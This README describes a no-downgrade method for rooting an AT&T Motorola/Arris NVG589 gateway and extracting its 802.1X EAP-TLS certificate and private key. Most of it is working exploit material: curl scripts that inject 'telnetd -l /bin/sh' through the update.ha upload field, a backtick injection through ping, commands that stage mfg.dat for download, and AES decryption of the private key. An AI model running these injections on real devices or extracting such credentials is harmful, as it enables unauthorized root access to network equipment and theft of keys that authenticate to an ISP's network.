# AT&T NVG589 — in-place root & EAP-TLS certificate extraction (no firmware downgrade)

A method to root an AT&T **Motorola/Arris NVG589** residential gateway and extract + decrypt its
**802.1X EAP-TLS credentials** — the device certificate, private key, and CA chain stored in the
`mfg` partition, which the gateway uses to authenticate to AT&T's network. What you do with the
extracted credentials afterward is out of scope for this repo.

**What makes this writeup different:** every existing NVG589 guide tells you to *downgrade the
firmware to 9.1.0h4d38* to re-enable the built-in telnet, then root from there. On modern
firmware that downgrade is blocked (the web updater rejects unsigned/old images with
"Firmware image is invalid"), which is where most people get stuck. This method **skips the
downgrade entirely** — it roots the gateway in place on **9.2.2h0d79** via a command injection
in `update.ha`, which is the same vector normally used only to *flash* an image.

---

## What's in this repo
- **`README.md`** — the full method (this document).
- **`scripts/root-nvg589.sh`** — no-downgrade root via the `update.ha` injection.
- **`scripts/inspect-mfg.py`** — read-only `mfg.dat` structure viewer.

**Not included, on purpose:**
- **Firmware images** — the `.bin` files are copyrighted (AT&T/Motorola/Commscope) and this
  method does not need them. They're hosted elsewhere, e.g. [MakiseKurisu/NVG589](https://github.com/MakiseKurisu/NVG589).
- **Device credentials** — no `mfg.dat`, certificates, private key, access code, or MAC. Those
  are unique to an individual line; keep yours private. A strict `.gitignore` blocks them here.

---

## 0. Prerequisites
- An AT&T NVG589 you control, reachable at its LAN IP (default `192.168.1.254`), on firmware in
  the 9.2.2 line (verified on `9.2.2h0d79`). You need its **device access code** (on the label).
- A Linux box for the extraction/decoding work (OpenSSL + Python 3).

Placeholders used below: `<GW>` = gateway IP, `<AC>` = access code.

---

## 1. Root the gateway in place (no downgrade) via `update.ha` injection

The gateway's web config CGIs take a per-request `nonce`. The firmware-update handler
(`update.ha`) is vulnerable to shell command injection through its `uploadfile` field. Instead
of injecting a flash command, inject `telnetd` to get a root shell — non-destructive, nothing
is flashed.

```bash
GW=192.168.1.254; AC='<AC>'; CJ=$(mktemp)

# 1. login nonce
NONCE=$(curl -s -c "$CJ" "http://$GW/cgi-bin/ipalloc.ha" \
  | grep -io "<input[^>]*nonce[^>]*>" | grep -io "value=['\"][^'\"]*" | sed -E "s/value=['\"]//" | head -1)

# 2. authenticate (302 = success)
curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/login.ha" \
  --data-urlencode "nonce=$NONCE" --data-urlencode "password=$AC" --data-urlencode "Continue=Continue" \
  -H "Origin: http://$GW" -H "Referer: http://$GW/cgi-bin/ipalloc.ha" -o /dev/null -w "login %{http_code}\n"

# 3. update.ha nonce (needs the session cookie)
NONCE2=$(curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/update.ha" \
  | grep -io "<input[^>]*nonce[^>]*>" | grep -io "value=['\"][^'\"]*" | sed -E "s/value=['\"]//" | head -1)

# 4. inject telnetd on port 9999 (root shell, no login)
curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/update.ha" \
  -F "nonce=$NONCE2" -F "Cancel=Cancel" -F "uploadfile=a && telnetd -l /bin/sh -p 9999" \
  -H "Origin: http://$GW" -H "Referer: http://$GW/cgi-bin/update.ha" -o /dev/null -w "inject %{http_code}\n"

# 5. confirm
sleep 3; (exec 3<>/dev/tcp/$GW/9999) 2>/dev/null && echo OPEN || echo closed
```

`OPEN` → connect with `nc $GW 9999` (bare `/bin/sh`, type blind). The shell dies on reboot and
installs nothing persistent. If `closed`, the injection is patched on your build — use the **downgrade fallback** just below.

### Fallback: firmware-downgrade route (patched / older firmware)

If the `update.ha` injection doesn't open port 9999, the classic route still works on many
builds: **downgrade to `9.1.0h4d38`**, which re-enables the NVG589's built-in telnet service
(AT&T disabled it in later firmware), then root through that.

1. **Get the firmware** — *not hosted here (copyright)*. `nbxvu9.1.0h4d38.bin` from
   [MakiseKurisu/NVG589](https://github.com/MakiseKurisu/NVG589) (`raw/master/nbxvu9.1.0h4d38.bin`);
   other `spnvg589-*` images in
   [iwleonards/extract-mfg](https://github.com/iwleonards/extract-mfg/tree/master/Firmware/NVG589).
2. **Flash it** from the web UI: `http://<GW>/cgi-bin/update.ha` → enter the access code → select
   the `.bin` → Update (may take two tries to stick).
   - **"Firmware image is invalid"** = the web updater is enforcing AT&T's signature check on your
     (newer) firmware and won't take the old image. If that happens *and* the `update.ha` injection
     is also patched, you're out of software options (see UART below).
3. **Root via built-in telnet** (MakiseKurisu method), once on 9.1.0:
   ```sh
   telnet <GW>                      # port 23; login: admin / <access code>
   ping `telnetd -l sh -p 9999`     # backtick command injection -> root telnetd
   telnet <GW> 9999                 # root shell: #
   ```

From a root shell (either route) continue to extraction below — it's identical.

> Reports on the 589 downgrade route are mixed; several people never got built-in telnet to open.
> The in-place `update.ha` injection above is the more reliable path where your firmware still has it.

### Last resort: UART / serial
If both software routes are closed, use the serial console (CFE bootloader) to flash/root over
TFTP. Out of scope here — see the MakiseKurisu wiki.

---

## 2. Extract `mfg.dat` + root certs

In the root shell (port 9999). `mfg.dat` lives on the `mfg` MTD partition; the web server serves
`/www/att/images` (read-only squashfs), so bind a writable dir over it to stage a download.

```sh
mkdir -p /tmp/certs /tmp/mfgmnt /tmp/images
mount -t jffs2 mtd:mfg /tmp/mfgmnt            # or: mount -t jffs2 /dev/mtdblock8 /tmp/mfgmnt
cp /tmp/mfgmnt/mfg.dat /tmp/certs/
cp /etc/rootcert/*.der /tmp/certs/
mount -o blind /tmp/images /www/att/images    # or: mount --bind
cd /tmp/certs && tar cf /tmp/images/gw.tar *.d*
```

On your Linux box:
```bash
mkdir -p ~/att-certs && cd ~/att-certs
curl -s -o gw.tar "http://192.168.1.254/images/gw.tar" && tar xvf gw.tar
```

You now have `mfg.dat` (128 KB) plus the AT&T/Motorola `.der` root/intermediate certs.

---

## 3. Decrypt the private key out of `mfg.dat`

`mfg.dat` is mostly erased flash; the real payload is the last 16 KiB — a small TLV table
(`magic 0x0E0C0A08 / 0x02040607`) indexing four items: **[0] private key (AES-encrypted,
flags=1), [1] client cert, [2]+[3] CA certs**. The device cert chain is plain DER; the RSA
private key is **AES-CBC encrypted**, which is why a dedicated decoder is needed.

**Key finding:** the **NVG589 uses the same AES key/IV family as the Arris BGW210-700**, so the
open-source `rssor/extract_bgw_certs` decoder (which ships the BGW210 key) decrypts an NVG589
`mfg.dat` unchanged — no need to lift `/bin/eap_tls_peer` off the box.

```bash
git clone https://github.com/rssor/extract_bgw_certs
python3 -m venv venv && ./venv/bin/pip install pycryptodome
./venv/bin/python extract_bgw_certs/extract_bgw_certs.py ~/att-certs/mfg.dat ~/att-certs/eapol.tgz
# -> "[+] Private key from BGW210-700 detected"
```

Verify the decrypted key actually pairs with the device cert (modulus hashes must match):
```bash
tar xzf eapol.tgz -C eapol --strip-components=1
diff <(openssl x509 -in eapol/client.der -inform DER -noout -modulus) \
     <(openssl rsa  -in eapol/privatekey.der -inform DER -noout -modulus) && echo "KEY MATCHES CERT"
```

Convert to PEM if you prefer it over DER:
```bash
openssl x509 -inform DER -in eapol/client.der     -out client.pem
openssl rsa  -inform DER -in eapol/privatekey.der -out private.pem
cp eapol/ca.pem ca.pem
```

(Alternative: devicelocksmith's closed-source `mfg_dat_decode` has a native Linux build and also
supports the NVG589.)

---

## Gotchas
- **"Firmware image is invalid" on downgrade** = signature check (`fwinsth: image is not signed`).
  Don't fight it — the in-place injection avoids the downgrade entirely.
- **`id`/`whoami` missing** in the gateway busybox — a successful `mount` proves you're root.
- Back up your extracted certs off-box — they're unique to that gateway and unrecoverable.
- Device-specific values (access code, MAC, serial) are secrets; keep them out of anything you share.

## Credits & references
- Nomotion "SharknAT&To" (2017) — the underlying Arris/Pace vulnerabilities
- MakiseKurisu/NVG589 — NVG589 rooting groundwork + downgrade firmware
- iwleonards/extract-mfg — mfg.dat/cert extraction automation
- rssor/extract_bgw_certs — open-source AES key-material decoder (BGW210 key works for NVG589)
- devicelocksmith.com — original EAP-TLS/mfg.dat decoder writeup
